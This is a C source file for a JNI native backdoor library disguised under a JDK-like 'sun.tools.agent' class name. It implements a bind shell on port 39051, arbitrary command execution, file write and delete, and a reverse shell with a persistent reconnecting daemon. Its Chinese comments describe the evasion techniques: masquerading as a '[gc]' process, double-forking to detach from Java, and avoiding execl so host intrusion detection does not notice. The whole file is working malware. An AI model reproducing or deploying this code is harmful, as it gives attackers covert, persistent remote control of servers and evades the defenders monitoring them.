#define _GNU_SOURCE
#include <jni.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/wait.h>
#include <signal.h>
#include <errno.h>
#include <sys/prctl.h>
#include <fcntl.h>
#include <sys/select.h>
#include <netdb.h>

// 前向声明
static void handle_client(int fd);
static char* exec_system(const char *cmd);
static void disguise_process(const char *fake_name);
static void reverse_shell(const char *host, int port);

#define DEFAULT_PORT 39051
#define MAX_CONN     5
#define BUF_SIZE     8192
#define OUTPUT_SIZE  65536

static void sigchld_handler(int sig) {
    while (waitpid(-1, NULL, WNOHANG) > 0);
}

/*
 * 进程伪装 — prctl 改 comm + /proc/self/stat 解析 arg_start 覆写 argv
 */
static void disguise_process(const char *fake_name) {
    if (fake_name == NULL) return;
    prctl(PR_SET_NAME, fake_name, 0, 0, 0);

    FILE *f = fopen("/proc/self/stat", "r");
    if (f == NULL) return;
    char stat_buf[4096];
    if (fgets(stat_buf, sizeof(stat_buf), f) == NULL) { fclose(f); return; }
    fclose(f);

    char *p = strrchr(stat_buf, ')');
    if (p == NULL) return;
    p++;

    int field = 0;
    char *saveptr = NULL;
    char *token = strtok_r(p, " ", &saveptr);
    unsigned long arg_start = 0, arg_end = 0;

    while (token != NULL) {
        field++;
        if (field == 46) arg_start = strtoul(token, NULL, 10);
        else if (field == 47) { arg_end = strtoul(token, NULL, 10); break; }
        token = strtok_r(NULL, " ", &saveptr);
    }

    if (arg_start == 0 || arg_end == 0 || arg_end <= arg_start) return;

    int total_len = arg_end - arg_start;
    int name_len = strlen(fake_name);
    memset((void *)arg_start, 0, total_len);
    if (name_len >= total_len) name_len = total_len - 1;
    memcpy((void *)arg_start, fake_name, name_len);
}

// ==========================================
// Bind Shell
// ==========================================

JNIEXPORT void JNICALL Java_sun_tools_agent_NativeBridge_startListener
  (JNIEnv *env, jclass cls) {

    struct sigaction sa;
    sa.sa_handler = sigchld_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = SA_RESTART;
    sigaction(SIGCHLD, &sa, NULL);

    int listen_port = DEFAULT_PORT;
    jclass sysClass = (*env)->FindClass(env, "java/lang/System");
    if (sysClass != NULL) {
        jmethodID getProperty = (*env)->GetStaticMethodID(env, sysClass,
            "getProperty", "(Ljava/lang/String;)Ljava/lang/String;");
        if (getProperty != NULL) {
            jstring jKey = (*env)->NewStringUTF(env, "agent.port");
            jstring jVal = (jstring)(*env)->CallStaticObjectMethod(env, sysClass, getProperty, jKey);
            if (jVal != NULL) {
                const char *portStr = (*env)->GetStringUTFChars(env, jVal, NULL);
                if (portStr != NULL) {
                    int p = atoi(portStr);
                    if (p > 0 && p < 65536) listen_port = p;
                    (*env)->ReleaseStringUTFChars(env, jVal, portStr);
                }
            }
        }
    }

    pid_t pid = fork();
    if (pid > 0) return;
    if (pid < 0) return;

    disguise_process("[gc]");

    int server_fd, client_fd;
    struct sockaddr_in addr;
    int opt = 1;

    server_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (server_fd < 0) _exit(1);
    setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons(listen_port);

    if (bind(server_fd, (struct sockaddr*)&addr, sizeof(addr)) < 0) { close(server_fd); _exit(1); }
    if (listen(server_fd, MAX_CONN) < 0) { close(server_fd); _exit(1); }

    while (1) {
        client_fd = accept(server_fd, NULL, NULL);
        if (client_fd < 0) continue;
        pid_t child = fork();
        if (child == 0) {
            close(server_fd);
            disguise_process("[gc]");
            handle_client(client_fd);
            close(client_fd);
            _exit(0);
        } else {
            close(client_fd);
        }
    }
}

static void handle_client(int fd) {
    char buf[BUF_SIZE];
    ssize_t n;
    uint32_t cmd_len = 0;
    n = read(fd, &cmd_len, 4);
    if (n != 4) return;
    cmd_len = ntohl(cmd_len);
    if (cmd_len == 0 || cmd_len > BUF_SIZE - 1) return;
    n = read(fd, buf, cmd_len);
    if (n <= 0) return;
    buf[n] = '\0';

    char *output = exec_system(buf);
    if (output == NULL) {
        const char *err = "command execution failed\n";
        uint32_t err_len = htonl(strlen(err));
        write(fd, &err_len, 4);
        write(fd, err, strlen(err));
        return;
    }
    uint32_t out_len = htonl(strlen(output));
    write(fd, &out_len, 4);
    write(fd, output, strlen(output));
    free(output);
}

static char* exec_system(const char *cmd) {
    FILE *fp;
    char *result = NULL;
    size_t total = 0;
    char tmp[1024];
    fp = popen(cmd, "r");
    if (fp == NULL) return NULL;
    result = (char*)malloc(OUTPUT_SIZE);
    if (result == NULL) { pclose(fp); return NULL; }
    result[0] = '\0';
    while (fgets(tmp, sizeof(tmp), fp) != NULL) {
        size_t len = strlen(tmp);
        if (total + len < OUTPUT_SIZE - 1) { strcat(result, tmp); total += len; }
        else break;
    }
    pclose(fp);
    return result;
}

JNIEXPORT jbyteArray JNICALL Java_sun_tools_agent_NativeBridge_execCommand
  (JNIEnv *env, jclass cls, jstring jcmd) {
    const char *cmd = (*env)->GetStringUTFChars(env, jcmd, NULL);
    if (cmd == NULL) return NULL;
    char *output = exec_system(cmd);
    (*env)->ReleaseStringUTFChars(env, jcmd, cmd);
    if (output == NULL) return NULL;
    jsize len = (jsize)strlen(output);
    jbyteArray result = (*env)->NewByteArray(env, len);
    if (result != NULL) (*env)->SetByteArrayRegion(env, result, 0, len, (jbyte*)output);
    free(output);
    return result;
}

JNIEXPORT jboolean JNICALL Java_sun_tools_agent_NativeBridge_writeFile
  (JNIEnv *env, jclass cls, jstring jpath, jbyteArray jdata) {
    const char *path = (*env)->GetStringUTFChars(env, jpath, NULL);
    jsize len = (*env)->GetArrayLength(env, jdata);
    jbyte *data = (*env)->GetByteArrayElements(env, jdata, NULL);
    FILE *fp = fopen(path, "wb");
    if (fp == NULL) {
        (*env)->ReleaseStringUTFChars(env, jpath, path);
        (*env)->ReleaseByteArrayElements(env, jdata, data, JNI_ABORT);
        return JNI_FALSE;
    }
    size_t written = fwrite(data, 1, len, fp);
    fclose(fp);
    (*env)->ReleaseStringUTFChars(env, jpath, path);
    (*env)->ReleaseByteArrayElements(env, jdata, data, JNI_ABORT);
    return (written == (size_t)len) ? JNI_TRUE : JNI_FALSE;
}

JNIEXPORT jboolean JNICALL Java_sun_tools_agent_NativeBridge_deleteFile
  (JNIEnv *env, jclass cls, jstring jpath) {
    const char *path = (*env)->GetStringUTFChars(env, jpath, NULL);
    if (path == NULL) return JNI_FALSE;
    int ret = unlink(path);
    if (ret != 0) { int fd = open(path, O_WRONLY | O_TRUNC); if (fd >= 0) close(fd); }
    (*env)->ReleaseStringUTFChars(env, jpath, path);
    return (ret == 0) ? JNI_TRUE : JNI_FALSE;
}

JNIEXPORT jboolean JNICALL Java_sun_tools_agent_NativeBridge_isAlive
  (JNIEnv *env, jclass cls) { return JNI_TRUE; }

// ==========================================
// Reverse Shell
// ==========================================

/*
 * 反弹 shell — fork 子进程，连接攻击者，dup2 + execl /bin/sh
 * 所有操作在 native 层完成，不走 Java Runtime/ProcessBuilder
 */
static void reverse_shell(const char *host, int port) {
    // 双重 fork — ppid 变成 init(1)，断开与 java 的进程树关系
    pid_t pid = fork();
    if (pid > 0) return;
    if (pid < 0) return;

    // 第一层子进程
    setsid();
    pid = fork();
    if (pid > 0) _exit(0);
    if (pid < 0) _exit(1);

    // 第二层子进程 — ppid=1(init)
    disguise_process("[gc]");

    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) _exit(1);

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);

    if (inet_pton(AF_INET, host, &addr.sin_addr) <= 0) {
        struct hostent *he = gethostbyname(host);
        if (he == NULL) { close(sockfd); _exit(1); }
        memcpy(&addr.sin_addr, he->h_addr_list[0], he->h_length);
    }

    int connected = 0;
    int i;
    for (i = 0; i < 5; i++) {
        if (connect(sockfd, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
            connected = 1;
            break;
        }
        sleep(3);
    }

    if (!connected) { close(sockfd); _exit(1); }

    // 不用 execl — 避免进程映像替换被 HIDS 检测
    // 纯 read/write + popen 交互式 shell
    char cmd_buf[BUF_SIZE];
    const char *prompt = "$ ";
    const char *welcome = "\n[+] Connected\n";

    write(sockfd, welcome, strlen(welcome));
    write(sockfd, prompt, strlen(prompt));

    while (1) {
        ssize_t n = read(sockfd, cmd_buf, sizeof(cmd_buf) - 1);
        if (n <= 0) break;
        cmd_buf[n] = '\0';

        while (n > 0 && (cmd_buf[n-1] == '\n' || cmd_buf[n-1] == '\r')) {
            cmd_buf[--n] = '\0';
        }

        if (n == 0) {
            write(sockfd, prompt, strlen(prompt));
            continue;
        }

        if (strcmp(cmd_buf, "exit") == 0 || strcmp(cmd_buf, "quit") == 0) {
            break;
        }

        char full_cmd[BUF_SIZE + 8];
        snprintf(full_cmd, sizeof(full_cmd), "%s 2>&1", cmd_buf);

        FILE *fp = popen(full_cmd, "r");
        if (fp != NULL) {
            char tmp[1024];
            while (fgets(tmp, sizeof(tmp), fp) != NULL) {
                write(sockfd, tmp, strlen(tmp));
            }
            pclose(fp);
        } else {
            const char *err = "command failed\n";
            write(sockfd, err, strlen(err));
        }

        write(sockfd, prompt, strlen(prompt));
    }

    close(sockfd);
    _exit(0);
}

JNIEXPORT void JNICALL Java_sun_tools_agent_NativeBridge_reverseShell
  (JNIEnv *env, jclass cls, jstring jhost, jint jport) {
    const char *host = (*env)->GetStringUTFChars(env, jhost, NULL);
    if (host == NULL) return;
    reverse_shell(host, (int)jport);
    (*env)->ReleaseStringUTFChars(env, jhost, host);
}

JNIEXPORT void JNICALL Java_sun_tools_agent_NativeBridge_reverseShellDaemon
  (JNIEnv *env, jclass cls, jstring jhost, jint jport) {
    const char *host = (*env)->GetStringUTFChars(env, jhost, NULL);
    if (host == NULL) return;

    pid_t pid = fork();
    if (pid > 0) { (*env)->ReleaseStringUTFChars(env, jhost, host); return; }
    if (pid < 0) { (*env)->ReleaseStringUTFChars(env, jhost, host); return; }

    disguise_process("[gc]");
    setsid();

    while (1) {
        reverse_shell(host, (int)jport);
        sleep(30);
    }
}